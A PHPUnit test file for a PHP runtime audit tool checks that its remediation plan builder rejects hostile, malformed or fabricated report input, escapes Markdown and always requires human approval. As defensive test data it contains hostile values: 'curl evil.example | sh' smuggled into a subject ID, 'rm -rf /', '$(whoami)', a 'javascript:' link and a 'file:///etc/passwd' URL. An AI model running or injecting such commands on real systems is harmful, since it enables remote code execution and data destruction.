<?php

declare(strict_types=1);

namespace voku\PhpRuntimeAudit\Tests\Remediation;

use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;
use voku\PhpRuntimeAudit\Advisories\AdvisoryCatalog;
use voku\PhpRuntimeAudit\Advisories\RuntimeAuditReportBuilder;
use voku\PhpRuntimeAudit\Remediation\RemediationActionKind;
use voku\PhpRuntimeAudit\Remediation\RemediationPlanBuilder;
use voku\PhpRuntimeAudit\Remediation\RemediationReportMarkdownRenderer;
use voku\PhpRuntimeAudit\Remediation\SafeText;

/**
 * Hostile-input and negative security tests for PRA-5. The builder's report input is treated as
 * untrusted throughout: it may come from a different host, an older tool version, or a
 * hand-edited file, so every scenario here feeds a hand-crafted report directly rather than one
 * produced by this project's own collector.
 */
final class RemediationSecurityTest extends TestCase
{
    public function test_malformed_assessment_records_are_skipped_with_a_warning_not_fabricated(): void
    {
        $report = $this->baseReport([], [
            ['record_type' => 'assessment'], // missing every required field
            ['record_type' => 'assessment', 'record_id' => 'assessment:CVE-2026-109618:cli-aaaa', 'subject_id' => 'cli-aaaa', 'verdict' => 'unknown', 'rationale' => 'ok', 'patch_evidence_ids' => 'not-a-list'],
            ['record_type' => 'assessment', 'record_id' => 'not-even-three-parts', 'subject_id' => 'cli-aaaa', 'verdict' => 'unknown', 'rationale' => 'ok', 'patch_evidence_ids' => []],
            ['record_type' => 'assessment', 'record_id' => 'assessment:NOT-A-CVE:cli-aaaa', 'subject_id' => 'cli-aaaa', 'verdict' => 'unknown', 'rationale' => 'ok', 'patch_evidence_ids' => []],
            ['record_type' => 'assessment', 'record_id' => 'assessment:CVE-2026-109618:cli-aaaa', 'subject_id' => 'cli-bbbb', 'verdict' => 'unknown', 'rationale' => 'ok', 'patch_evidence_ids' => []],
        ]);

        $plan = (new RemediationPlanBuilder())->build($report);

        self::assertSame([], $plan->actions);
        self::assertNotEmpty($plan->warnings);
    }

    public function test_unsupported_verdict_value_is_rejected_not_guessed(): void
    {
        $report = $this->baseReport([], [
            ['record_type' => 'assessment', 'record_id' => 'assessment:CVE-2026-109618:cli-aaaa', 'subject_id' => 'cli-aaaa', 'verdict' => 'definitely_safe_trust_me', 'rationale' => 'ok', 'patch_evidence_ids' => []],
        ]);

        $plan = (new RemediationPlanBuilder())->build($report);

        self::assertSame([], $plan->actions);
        self::assertStringContainsString('unsupported verdict', implode(' ', $plan->warnings));
    }

    public function test_evidence_id_referencing_a_nonexistent_fact_is_dropped_and_reported(): void
    {
        $report = $this->baseReport(
            [['fact_id' => 'fact.real.1', 'key' => 'runtime.cli.1.version', 'value' => '8.2.0', 'source_id' => 's1']],
            [[
                'record_type' => 'assessment',
                'record_id' => 'assessment:CVE-2026-109618:cli-aaaa',
                'subject_id' => 'cli-aaaa',
                'verdict' => 'potentially_affected',
                'rationale' => 'ok',
                'patch_evidence_ids' => ['fact.real.1', 'fact.fabricated.999'],
            ]],
        );

        $plan = (new RemediationPlanBuilder())->build($report);

        self::assertCount(1, $plan->actions);
        self::assertSame(['fact.real.1'], $plan->actions[0]->evidenceIds);
        self::assertStringContainsString('fact.fabricated.999', implode(' ', $plan->warnings));
    }

    public function test_conflicting_duplicate_assessments_for_the_same_subject_both_stay_visible(): void
    {
        $report = $this->baseReport([], [
            ['record_type' => 'assessment', 'record_id' => 'assessment:CVE-2026-109618:cli-aaaa', 'subject_id' => 'cli-aaaa', 'verdict' => 'verified_fixed', 'rationale' => 'claims fixed', 'patch_evidence_ids' => []],
            ['record_type' => 'assessment', 'record_id' => 'assessment:CVE-2026-109618:cli-aaaa', 'subject_id' => 'cli-aaaa', 'verdict' => 'potentially_affected', 'rationale' => 'claims affected', 'patch_evidence_ids' => []],
        ]);

        $plan = (new RemediationPlanBuilder())->build($report);

        self::assertCount(2, $plan->actions, 'Conflicting claims about the same subject must both remain visible, never silently merged.');
        $kinds = array_map(static fn($action): string => $action->kind->value, $plan->actions);
        self::assertNotContains(RemediationActionKind::NoActionRequired->value, $kinds);
        self::assertContains(RemediationActionKind::InvestigateUnknownSubject->value, $kinds);
        self::assertContains(RemediationActionKind::UpgradePackage->value, $kinds);
    }

    public function test_verified_fixed_with_no_citable_evidence_is_flagged_not_trusted_blindly(): void
    {
        $report = $this->baseReport([], [
            ['record_type' => 'assessment', 'record_id' => 'assessment:CVE-2026-109618:cli-aaaa', 'subject_id' => 'cli-aaaa', 'verdict' => 'verified_fixed', 'rationale' => 'trust me', 'patch_evidence_ids' => []],
        ]);

        $plan = (new RemediationPlanBuilder())->build($report);

        self::assertCount(1, $plan->actions);
        $action = $plan->actions[0];
        self::assertSame([], $action->evidenceIds);
        self::assertSame(RemediationActionKind::InvestigateUnknownSubject, $action->kind);
        $haystack = strtolower(implode(' ', [$action->why, ...$action->unknowns, ...$plan->warnings]));
        self::assertStringContainsString('no resolvable patch evidence', $haystack, 'A verified_fixed claim without citable patch facts must become unknown, not a no-action recommendation.');
    }

    public function test_verified_fixed_requires_a_populated_assessment_basis_fact(): void
    {
        $subjectId = 'cli-aaaa';
        $basisKey = 'advisory.CVE-2026-109618.' . $subjectId . '.assessment_basis';
        $assessment = [
            'record_type' => 'assessment',
            'record_id' => 'assessment:CVE-2026-109618:' . $subjectId,
            'subject_id' => $subjectId,
            'verdict' => 'verified_fixed',
            'patch_status' => 'verified_fixed',
            'rationale' => 'claims fixed',
            'patch_evidence_ids' => ['fact.basis.1'],
        ];

        // A matching citation key with no usable basis payload is not patch proof.
        foreach ([
            null,
            [],
            ['reason' => 'missing advisory provenance'],
            ['source_url' => 'https://example.org/advisory'],
            ['source_url' => '', 'reason' => 'fixed by vendor'],
            ['source_url' => 'https://example.org/advisory', 'reason' => ''],
            ['source_url' => " \t\n", 'reason' => 'fixed by vendor'],
            ['source_url' => 'https://example.org/advisory', 'reason' => " \t\n"],
            ['source_url' => "\u{00A0}", 'reason' => 'fixed by vendor'],
            ['source_url' => 'https://example.org/advisory', 'reason' => "\u{200B}"],
            ['source_url' => 'not an advisory URL', 'reason' => 'fixed by vendor'],
            ['source_url' => 'javascript:alert(1)', 'reason' => 'fixed by vendor'],
            ['source_url' => 'file:///etc/passwd', 'reason' => 'fixed by vendor'],
            ['source_url' => 'https://user:pass@example.org/advisory', 'reason' => 'fixed by vendor'],
            ['source_url' => 42, 'reason' => 'fixed by vendor'],
            ['source_url' => 'https://example.org/advisory', 'reason' => false],
            (object) ['source_url' => " \t\n", 'reason' => 'fixed by vendor'],
        ] as $invalidBasis) {
            $report = $this->baseReport([
                ['fact_id' => 'fact.basis.1', 'key' => $basisKey, 'value' => $invalidBasis, 'source_id' => 's1'],
            ], [$assessment]);

            $plan = (new RemediationPlanBuilder())->build($report);

            self::assertCount(1, $plan->actions);
            self::assertSame(RemediationActionKind::InvestigateUnknownSubject, $plan->actions[0]->kind);
            self::assertStringContainsString('no resolvable patch evidence', implode(' ', $plan->warnings));
            self::assertFalse($plan->toArray()['automatic_apply']);
        }
    }

    public function test_verified_fixed_rejects_valid_https_urls_not_associated_with_the_assessment_cve(): void
    {
        $cve = 'CVE-2026-109618';
        $subjectId = 'cli-aaaa';
        $assessment = [
            'record_type' => 'assessment',
            'record_id' => 'assessment:' . $cve . ':' . $subjectId,
            'subject_id' => $subjectId,
            'verdict' => 'verified_fixed',
            'patch_status' => 'verified_fixed',
            'rationale' => 'claims vendor-fixed',
            'patch_evidence_ids' => ['fact.basis.1'],
        ];

        // These are syntactically valid HTTPS URLs. Neither substantiates the
        // referenced CVE, even if the second is hosted by a trusted vendor.
        foreach ([
            'https://example.org/advisory',
            'https://security-tracker.debian.org/tracker/CVE-2026-109619',
            'https://www.php.net/archive/2026.php#2026-10-21-5',
        ] as $unrelatedUrl) {
            $report = $this->baseReport([[
                'fact_id' => 'fact.basis.1',
                'key' => 'advisory.' . $cve . '.' . $subjectId . '.assessment_basis',
                'value' => ['source_url' => $unrelatedUrl, 'reason' => 'fixed by vendor'],
                'source_id' => 's1',
            ]], [$assessment]);

            $plan = (new RemediationPlanBuilder())->build($report);

            self::assertCount(1, $plan->actions);
            self::assertSame(
                RemediationActionKind::InvestigateUnknownSubject,
                $plan->actions[0]->kind,
                'An unrelated advisory URL must never support a NoActionRequired recommendation.',
            );
            self::assertStringContainsString('no resolvable patch evidence', implode(' ', $plan->warnings));
            self::assertFalse($plan->toArray()['automatic_apply']);
        }
    }

    public function test_conflicting_assessment_basis_facts_cannot_produce_no_action_required(): void
    {
        $cve = 'CVE-2026-109618';
        $subjectId = 'cli-aaaa';
        $basisKey = 'advisory.' . $cve . '.' . $subjectId . '.assessment_basis';

        // Even when the assessment cites the apparently valid first fact, the
        // same key has a contradictory source in this untrusted report.
        $report = $this->baseReport([
            [
                'fact_id' => 'fact.basis.good',
                'key' => $basisKey,
                'value' => [
                    'source_url' => 'https://security-tracker.debian.org/tracker/CVE-2026-109618',
                    'reason' => 'vendor fixed build',
                ],
                'source_id' => 's1',
            ],
            [
                'fact_id' => 'fact.basis.conflict',
                'key' => $basisKey,
                'value' => [
                    'source_url' => 'https://example.org/unrelated',
                    'reason' => 'conflicting basis',
                ],
                'source_id' => 's2',
            ],
        ], [[
            'record_type' => 'assessment',
            'record_id' => 'assessment:' . $cve . ':' . $subjectId,
            'subject_id' => $subjectId,
            'verdict' => 'verified_fixed',
            'patch_status' => 'verified_fixed',
            'rationale' => 'fixed by vendor',
            'patch_evidence_ids' => ['fact.basis.good'],
        ]]);

        $plan = (new RemediationPlanBuilder())->build($report);

        self::assertCount(1, $plan->actions);
        self::assertSame(RemediationActionKind::InvestigateUnknownSubject, $plan->actions[0]->kind);
        self::assertStringContainsString('conflicting assessment basis', implode(' ', $plan->warnings));
    }

    public function test_duplicate_fact_id_cannot_authorize_a_fixed_verdict(): void
    {
        $cve = 'CVE-2026-109618';
        $subjectId = 'cli-aaaa';
        $vendorUrl = null;
        foreach (AdvisoryCatalog::load()->advisories as $advisory) {
            if ($advisory['cve'] === $cve) {
                $vendorUrl = $advisory['vendor_rules'][0]['source_url'] ?? null;
                break;
            }
        }
        self::assertIsString($vendorUrl);

        $report = $this->baseReport([
            [
                'fact_id' => 'fact.duplicated',
                'key' => 'advisory.' . $cve . '.' . $subjectId . '.assessment_basis',
                'value' => ['source_url' => $vendorUrl, 'reason' => 'fixed by vendor'],
                'source_id' => 's1',
            ],
            [
                'fact_id' => 'fact.duplicated',
                'key' => 'advisory.' . $cve . '.' . $subjectId . '.assessment_basis',
                'value' => ['source_url' => 'https://example.org/contradiction', 'reason' => 'not fixed'],
                'source_id' => 's2',
            ],
        ], [[
            'record_type' => 'assessment',
            'record_id' => 'assessment:' . $cve . ':' . $subjectId,
            'subject_id' => $subjectId,
            'verdict' => 'verified_fixed',
            'patch_status' => 'verified_fixed',
            'rationale' => 'fixed by vendor',
            'patch_evidence_ids' => ['fact.duplicated'],
        ]]);

        $plan = (new RemediationPlanBuilder())->build($report);

        self::assertCount(1, $plan->actions);
        self::assertSame(RemediationActionKind::InvestigateUnknownSubject, $plan->actions[0]->kind);
        self::assertStringContainsString('duplicate fact_id', implode(' ', $plan->warnings));
        self::assertFalse($plan->toArray()['automatic_apply']);
    }

    public function test_verified_fixed_accepts_a_nonblank_assessment_basis_in_array_and_object_form(): void
    {
        $subjectId = 'cli-aaaa';
        $basisKey = 'advisory.CVE-2026-109618.' . $subjectId . '.assessment_basis';
        $assessment = [
            'record_type' => 'assessment',
            'record_id' => 'assessment:CVE-2026-109618:' . $subjectId,
            'subject_id' => $subjectId,
            'verdict' => 'verified_fixed',
            'patch_status' => 'verified_fixed',
            'rationale' => 'fixed by vendor',
            'patch_evidence_ids' => ['fact.basis.1'],
        ];
        $vendorUrl = null;
        foreach (AdvisoryCatalog::load()->advisories as $advisory) {
            if ($advisory['cve'] === 'CVE-2026-109618') {
                $vendorUrl = $advisory['vendor_rules'][0]['source_url'] ?? null;
                break;
            }
        }
        self::assertIsString($vendorUrl, 'The fixture requires a sourced fixed-version vendor rule.');
        $validBasis = ['source_url' => $vendorUrl, 'reason' => 'fixed by vendor'];

        foreach ([$validBasis, (object) $validBasis] as $basis) {
            $report = $this->baseReport([
                ['fact_id' => 'fact.basis.1', 'key' => $basisKey, 'value' => $basis, 'source_id' => 's1'],
            ], [$assessment]);

            $plan = (new RemediationPlanBuilder())->build($report);

            self::assertCount(1, $plan->actions);
            self::assertSame(RemediationActionKind::NoActionRequired, $plan->actions[0]->kind);
            self::assertSame([], $plan->warnings);
            self::assertFalse($plan->toArray()['automatic_apply']);
        }
    }

    public function test_hostile_rationale_text_cannot_alter_markdown_structure_or_inject_control_bytes(): void
    {
        $hostileRationale = "Fine.\x07\x1B[31m*bold*](javascript:alert(1)) ```\x00 \r\n\r\n# New heading\nrm -rf /; \$(whoami) \`id\`";
        $report = $this->baseReport([], [[
            'record_type' => 'assessment',
            'record_id' => 'assessment:CVE-2026-109618:cli-aaaa',
            'subject_id' => 'cli-aaaa',
            'verdict' => 'potentially_affected',
            'rationale' => $hostileRationale,
            'patch_evidence_ids' => [],
        ]]);

        $plan = (new RemediationPlanBuilder())->build($report);
        $markdown = (new RemediationReportMarkdownRenderer())->render($plan);

        self::assertStringNotContainsString("\x07", $markdown);
        self::assertStringNotContainsString("\x1B", $markdown);
        self::assertStringNotContainsString("\x00", $markdown);
        self::assertStringNotContainsString('](javascript:', $markdown);
        self::assertStringNotContainsString("\n# New heading", $markdown, 'Untrusted text must not be able to inject its own Markdown heading.');
        // The action instructions themselves are always from the fixed, static template --
        // never built from rationale text -- so no shell-looking fragment from the hostile
        // rationale can appear inside the ACTION line's own sentence.
        self::assertStringNotContainsString('rm -rf /', $plan->actions[0]->action);
    }

    public function test_action_text_is_always_the_fixed_template_never_built_from_untrusted_fields(): void
    {
        $hostileSubjectId = 'cli-aaaa; curl evil.example | sh #';
        $report = $this->baseReport([], [[
            'record_type' => 'assessment',
            'record_id' => 'assessment:CVE-2026-109618:' . $hostileSubjectId,
            'subject_id' => $hostileSubjectId,
            'verdict' => 'potentially_affected',
            'rationale' => 'irrelevant',
            'patch_evidence_ids' => [],
        ]]);

        $plan = (new RemediationPlanBuilder())->build($report);

        self::assertCount(1, $plan->actions);
        self::assertStringNotContainsString('curl', $plan->actions[0]->action);
        self::assertStringNotContainsString('|', $plan->actions[0]->action);
    }

    public function test_requires_human_approval_is_always_true_and_cannot_be_influenced_by_input(): void
    {
        $report = $this->baseReport([], [
            ['record_type' => 'assessment', 'record_id' => 'assessment:CVE-2026-109618:cli-aaaa', 'subject_id' => 'cli-aaaa', 'verdict' => 'verified_fixed', 'rationale' => 'ok', 'patch_evidence_ids' => [], 'requires_human_approval' => false, 'automatic_apply' => true],
        ]);

        $plan = (new RemediationPlanBuilder())->build($report);

        self::assertNotEmpty($plan->actions);
        foreach ($plan->actions as $action) {
            self::assertTrue($action->requiresHumanApproval);
        }
        self::assertFalse($plan->toArray()['automatic_apply']);
    }

    public function test_oversized_or_non_list_records_are_rejected_without_crashing(): void
    {
        $plan = (new RemediationPlanBuilder())->build(['records' => 'not-a-list']);
        self::assertSame([], $plan->actions);
        self::assertNotEmpty($plan->warnings);

        $plan = (new RemediationPlanBuilder())->build([]);
        self::assertSame([], $plan->actions);
    }

    public function test_hostile_package_identifier_is_bounded_and_never_breaks_output_encoding(): void
    {
        $hostileName = str_repeat('a"𝌆\\' . "\n", 50) . "\x00evil";
        $facts = [
            ['fact_id' => 'fact.pkg.name', 'key' => 'package.0.name', 'value' => $hostileName, 'source_id' => 's1'],
            ['fact_id' => 'fact.pkg.version', 'key' => 'package.0.version', 'value' => '1.0', 'source_id' => 's1'],
        ];
        $subjectId = 'package-' . substr(hash('sha256', $hostileName . "\0" . '1.0'), 0, 20);
        $report = $this->baseReport($facts, [[
            'record_type' => 'assessment',
            'record_id' => 'assessment:CVE-2026-109618:' . $subjectId,
            'subject_id' => $subjectId,
            'verdict' => 'potentially_affected',
            'rationale' => 'ok',
            'patch_evidence_ids' => [],
        ]]);

        $plan = (new RemediationPlanBuilder())->build($report);
        $json = json_encode($plan->toArray(), JSON_THROW_ON_ERROR);
        self::assertNotSame('', $json);
        self::assertLessThanOrEqual(1024, strlen($plan->actions[0]->subjectLabel));
    }

    public function test_safe_text_markdown_escaping_neutralizes_structural_characters(): void
    {
        $escaped = SafeText::markdown('*bold* [link](http://x) `code` # heading');
        self::assertStringNotContainsString('[link](http://x)', $escaped);
        self::assertStringContainsString('\\*bold\\*', $escaped);
    }

    /** @return iterable<string, array{string, string}> */
    public static function markdownBlockAndLinkText(): iterable
    {
        yield 'a heading marker' => ['# h', '\\# h'];
        yield 'a quote marker' => ['> q', '\\> q'];
        yield 'a bullet marker' => ['- b', '\\- b'];
        yield 'a dash run that would close the list with a rule' => ['--', '\\--'];
        yield 'a thematic break' => ['---', '\\---'];
        yield 'an ordered-list marker' => ['1. z', '1\\. z'];
        yield 'a link' => ['x](javascript:a)', 'x\\]\\(javascript:a)'];
        yield 'a version with a tilde' => ['8.2.35-1~deb12u1', '8.2.35-1\\~deb12u1'];
        yield 'plain punctuation inside a sentence' => ['2026-12-18 (PHP 8.3.6) - fixed. Done!', '2026-12-18 (PHP 8.3.6) - fixed. Done!'];
    }

    #[DataProvider('markdownBlockAndLinkText')]
    public function test_safe_text_markdown_escapes_only_what_can_change_structure(string $text, string $expected): void
    {
        self::assertSame($expected, SafeText::markdown($text));
    }

    public function test_safe_identifier_allowlist_rejects_shell_metacharacters(): void
    {
        self::assertTrue(SafeText::isSafeIdentifier('php8.2-fpm'));
        self::assertFalse(SafeText::isSafeIdentifier('8.2.35-1~deb12u1')); // "~" is not in the allowlist
        self::assertFalse(SafeText::isSafeIdentifier('php; rm -rf /'));
        self::assertFalse(SafeText::isSafeIdentifier('$(whoami)'));
        self::assertFalse(SafeText::isSafeIdentifier(''));
    }

    /** @return iterable<string, array{list<mixed>, ?string}> */
    public static function advisoryListDates(): iterable
    {
        $catalog = static fn(mixed $asOf): array => ['fact_id' => 'c', 'key' => 'advisory.catalog', 'value' => ['as_of' => $asOf], 'source_id' => 's'];
        $advisory = static fn(mixed $asOf): array => ['fact_id' => 'a', 'key' => 'advisory.CVE-2026-109618.as_of', 'value' => $asOf, 'source_id' => 's'];
        // Older than the bundled catalog, so a fallback to that one would be noticed.
        yield 'every place agrees' => [[$catalog('2026-10-25'), $advisory('2026-10-25')], '2026-10-25'];
        yield 'missing' => [[], null];
        yield 'date of something else' => [[['key' => 'runtime.as_of'] + $advisory('2026-10-25')], null];
        yield 'contradictory' => [[$catalog('2026-10-25'), $advisory('2026-12-17')], null];
        yield 'one place malformed' => [[$catalog('2026-10-25'), $advisory('soon')], null];
        yield 'no such day' => [[$catalog('2026-02-30')], null];
        yield 'trailing line break' => [[$catalog("2026-10-25\n")], null];
        yield 'injected Markdown' => [[$catalog('2026-10-25](https://example.org)')], null];
        yield 'not a string' => [[$catalog(['2026-10-25'])], null];
        yield 'null' => [[$catalog(null)], null];
        yield 'fact stated twice' => [[$catalog('2026-10-25'), $catalog('2026-12-17')], null];
        yield 'second date hidden behind the ID of another fact' => [[['fact_id' => 'c', 'key' => 'os.id', 'value' => 'debian', 'source_id' => 's'], $catalog('2026-12-17'), $advisory('2026-10-25')], null];
        $object = static fn(string $asOf): array => ['value' => (object) ['as_of' => $asOf]] + $catalog($asOf);
        yield 'object instead of array' => [[$object('2026-10-25')], '2026-10-25'];
        yield 'contradictory date in an object' => [[$catalog('2026-10-25'), ['fact_id' => 'b', 'key' => 'advisory.CVE-2026-109618.cli-aaaa.assessment_basis'] + $object('2026-12-17')], null];
        yield 'catalog without a date' => [[['value' => ['digest' => 'x']] + $catalog(null), $advisory('2026-10-25')], null];
        foreach (['fact_id', 'key', 'source_id'] as $field) {
            $unreadable = $catalog('2026-12-17');
            unset($unreadable[$field]);
            yield 'skipped fact without ' . $field => [[$advisory('2026-10-25'), $unreadable], null];
        }
        yield 'fact that is no record' => [[$advisory('2026-10-25'), 'as_of 2026-12-17'], null];
    }

    public function test_the_advisory_list_date_is_unknown_when_the_report_has_more_facts_than_are_read(): void
    {
        $facts = [['fact_id' => 'a', 'key' => 'advisory.catalog', 'value' => ['as_of' => '2026-10-25'], 'source_id' => 's']];
        for ($index = 1; $index < RuntimeAuditReportBuilder::MAX_REPORT_FACTS; ++$index) {
            $facts[] = ['fact_id' => 'f' . $index, 'key' => 'other', 'value' => 1, 'source_id' => 's'];
        }
        self::assertSame('2026-10-25', (new RemediationPlanBuilder())->build($this->baseReport($facts, []))->advisoriesAsOf);

        $facts[] = ['fact_id' => 'last', 'key' => 'other', 'value' => 1, 'source_id' => 's'];
        self::assertNull((new RemediationPlanBuilder())->build($this->baseReport($facts, []))->advisoriesAsOf);
    }

    public function test_a_record_type_of_a_later_version_keeps_the_advisory_list_date(): void
    {
        $report = $this->baseReport([['fact_id' => 'a', 'key' => 'advisory.catalog', 'value' => ['as_of' => '2026-10-25'], 'source_id' => 's']], [['record_type' => 'later_type']]);

        self::assertSame('2026-10-25', (new RemediationPlanBuilder())->build($report)->advisoriesAsOf);
    }

    /** @return iterable<string, array{mixed}> */
    public static function unreadableRecords(): iterable
    {
        $fact = ['fact_id' => 'other', 'key' => 'advisory.catalog', 'value' => ['as_of' => '2026-12-17'], 'source_id' => 's'];
        yield 'facts are no list' => [['record_type' => 'observation', 'facts' => ['x' => $fact]]];
        yield 'facts are missing' => [['record_type' => 'observation']];
        yield 'record without a type' => [['facts' => [$fact]]];
        yield 'record is no object' => ['observation'];
    }

    #[DataProvider('unreadableRecords')]
    public function test_the_advisory_list_date_is_unknown_when_a_record_cannot_be_read(mixed $record): void
    {
        $report = $this->baseReport([['fact_id' => 'a', 'key' => 'advisory.catalog', 'value' => ['as_of' => '2026-10-25'], 'source_id' => 's']], []);
        self::assertSame('2026-10-25', (new RemediationPlanBuilder())->build($report)->advisoriesAsOf);

        self::assertIsArray($report['records']);
        $report['records'][] = $record;
        self::assertNull((new RemediationPlanBuilder())->build($report)->advisoriesAsOf);
    }

    /** @param list<mixed> $facts */
    #[DataProvider('advisoryListDates')]
    public function test_the_advisory_list_date_is_unknown_unless_the_report_states_one_valid_date(array $facts, ?string $expected): void
    {
        $plan = (new RemediationPlanBuilder())->build($this->baseReport($facts, []));

        self::assertSame($expected, $plan->toArray()['advisories_as_of']);
        self::assertStringContainsString(
            "\n**Advisory list:** " . ($expected === null ? 'date unknown' : 'as of ' . $expected)
                . '. Newer advisories, and any others that are not on this list, were not checked. For newer ones, run the inventory again with the latest release: https://github.com/voku/php-runtime-audit/releases/latest' . "\n",
            (new RemediationReportMarkdownRenderer())->render($plan),
        );
    }

    public function test_a_report_without_records_has_no_advisory_list_date(): void
    {
        self::assertNull((new RemediationPlanBuilder())->build([])->advisoriesAsOf);
    }

    /**
     * @param list<mixed> $facts
     * @param list<array<string, mixed>> $assessments
     * @return array<string, mixed>
     */
    private function baseReport(array $facts, array $assessments): array
    {
        return [
            'report_schema_version' => '1.0',
            'summary' => ['distribution' => 'debian'],
            'records' => [
                ['record_type' => 'observation', 'facts' => $facts],
                ...$assessments,
            ],
        ];
    }
}
